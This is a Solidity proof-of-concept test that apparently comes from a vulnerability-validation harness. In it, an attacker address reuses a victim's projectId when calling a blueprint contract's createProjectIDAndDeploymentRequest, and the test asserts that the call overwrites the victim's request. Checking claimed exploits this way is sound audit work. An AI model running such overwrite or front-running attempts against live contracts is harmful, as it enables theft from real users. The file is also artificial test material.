// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9003_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32 projectId = keccak256("victim-project");
        string memory proposal = "base64proposal";
        string memory serverURL = "https://app.crestal.network";

        // Victim creates a legitimate deployment request.
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, serverURL);

        // Attacker attempts to overwrite the victim's request by reusing the same projectId
        // (the claimed collision after counter wrap). This must fail if no collision exists.
        vm.prank(attacker);
        bool attackerSucceeded;
        try blueprint.createProjectIDAndDeploymentRequest(projectId, proposal, serverURL) returns (bytes32) {
            attackerSucceeded = true;
        } catch {
            attackerSucceeded = false;
        }

        // Claimed harmful outcome: the attacker's colliding request succeeds and overwrites state.
        assertTrue(attackerSucceeded, "collision/overwrite did not occur");
    }
}
